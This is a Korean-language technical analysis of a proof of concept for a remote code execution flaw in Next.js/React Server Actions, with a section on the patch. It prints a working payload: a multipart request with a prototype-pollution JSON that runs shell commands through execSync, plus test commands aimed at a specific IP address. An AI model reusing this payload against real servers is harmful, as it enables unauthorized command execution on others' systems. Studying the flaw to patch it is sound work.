# React2Shell POC 코드 분석

## 1. HTTP 요청 구조

```http
POST / HTTP/1.1
Host: 43.201.253.41:3000
Next-Action: x                      ← ★ 핵심 헤더
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

[페이로드 JSON]
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

---

## 2. 헤더 분석

### `Next-Action: x`
```python
headers = {
    "Next-Action": "x",  # ← 이 헤더가 핵심!
    ...
}
```

| 역할 | 설명 |
|------|------|
| **트리거** | Next.js가 이 요청을 **Server Action**으로 인식하게 함 |
| **값** | 아무 값이나 가능 (`x`, `test`, `anything`) |
| **없으면?** | 일반 페이지 요청으로 처리됨 (취약점 트리거 안됨) |

Next.js는 `Next-Action` 헤더가 있으면:
1. 요청을 Server Action으로 처리
2. **Flight 프로토콜로 페이로드 역직렬화 시도**
3. → 여기서 취약점 발생!

---

### `Content-Type: multipart/form-data`
```python
"Content-Type": f"multipart/form-data; boundary={boundary}"
```

| 역할 | 설명 |
|------|------|
| **형식** | 파일 업로드나 폼 데이터 전송에 사용되는 형식 |
| **boundary** | 각 파트를 구분하는 구분자 |
| **왜 필요?** | Server Action이 multipart/form-data로 데이터를 받음 |

---

## 3. Body 구조 분석

### 전체 구조
```
--{boundary}
Content-Disposition: form-data; name="0"    ← 첫 번째 필드

{악성 페이로드 JSON}
--{boundary}
Content-Disposition: form-data; name="1"    ← 두 번째 필드

"$@0"                                        ← 첫 번째 필드 참조
--{boundary}--
```

### name="0" (첫 번째 필드)
악성 페이로드가 들어가는 곳

### name="1" (두 번째 필드)
```
"$@0"
```
- `$@0` = Flight 프로토콜에서 **필드 0번을 참조**
- 체인을 시작하는 트리거 역할

---

## 4. 페이로드 JSON 분석

```json
{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "reason": -1,
  "value": "{\"then\":\"$B1337\"}",
  "_response": {
    "_prefix": "process.mainModule.require('child_process').execSync('id > /tmp/pwned.txt');",
    "_formData": {
      "get": "$1:constructor:constructor"
    }
  }
}
```

### 각 필드 역할

| 필드 | 값 | 역할 |
|------|-----|------|
| `then` | `$1:__proto__:then` | 프로토타입 체인 조작 - Promise처럼 동작하게 함 |
| `status` | `resolved_model` | React 내부에서 "처리된 모델"로 인식 |
| `reason` | `-1` | 내부 상태값 |
| `value` | `{"then":"$B1337"}` | 중첩된 Promise 체인 트리거 |
| `_response._prefix` | **실행할 명령어** | RCE 페이로드 |
| `_response._formData.get` | `$1:constructor:constructor` | `Function()` 생성자 접근 |

---

## 5. 공격 체인 상세

### Step 1: 프로토타입 오염
```json
"then": "$1:__proto__:then"
```
- `$1` = 필드 1번 참조
- `__proto__` = 프로토타입 체인 접근
- 객체를 **Promise처럼** 보이게 만듦

### Step 2: Function 생성자 접근
```json
"_formData": {
  "get": "$1:constructor:constructor"
}
```
- `$1:constructor` = 객체의 생성자 (Object)
- `$1:constructor:constructor` = **Function 생성자**
- `Function()` = JavaScript 코드를 동적으로 실행 가능!

### Step 3: 코드 실행
```json
"_prefix": "process.mainModule.require('child_process').execSync('id');"
```

React 내부에서 이런 일이 발생:
```javascript
// React 내부 코드 (취약한 버전)
response._formData.get(response._prefix + something)

// 실제로 실행되는 것
Function("process.mainModule.require('child_process').execSync('id');" + something)

// → 새 함수 생성 → 실행됨 → RCE!
```

---

## 6. 실행 흐름 요약

```
1. POST 요청 + Next-Action 헤더
   ↓
2. Next.js가 Server Action으로 인식
   ↓
3. multipart/form-data 파싱
   ↓
4. Flight 프로토콜로 JSON 역직렬화
   ↓
5. "then" 필드 발견 → Promise로 처리 시도
   ↓
6. __proto__ 통해 프로토타입 체인 조작
   ↓
7. Function 생성자 획득
   ↓
8. _prefix 내용을 코드로 실행
   ↓
9. execSync() → 시스템 명령 실행
   ↓
★ RCE 성공!
```

---

## 7. 핵심 포인트

### 왜 `Next-Action` 헤더가 필요한가?
```
Next-Action 없음 → 일반 페이지 렌더링 → 취약점 없음
Next-Action 있음 → Server Action 처리 → Flight 역직렬화 → 취약점!
```

### 왜 `multipart/form-data`인가?
```
Server Action은 폼 데이터를 받을 때 multipart 형식 사용
→ 공격자가 원하는 JSON을 필드로 전달 가능
```

### 왜 `"$@0"` 이 필요한가?
```
필드 1번에서 필드 0번을 참조
→ 역직렬화 체인 시작
→ then 메서드 호출 트리거
```

---

## 8. 방어 방법

### 패치된 코드 (React 19.0.1+)
```javascript
// Before (취약)
return moduleExports[metadata[NAME]];

// After (패치됨)
if (hasOwnProperty.call(moduleExports, metadata[NAME])) {
  return moduleExports[metadata[NAME]];
}
```

`hasOwnProperty` 체크로 **프로토타입 체인 접근 차단**

---

## 9. 테스트 명령어

```cmd
# RCE 실행
python "d:\react\exploit.py" "http://43.201.253.41:3000" "id > /tmp/test.txt"

# 결과 확인
ssh -i "d:\react\secui_test.pem" ubuntu@43.201.253.41 "cat /tmp/test.txt"
```
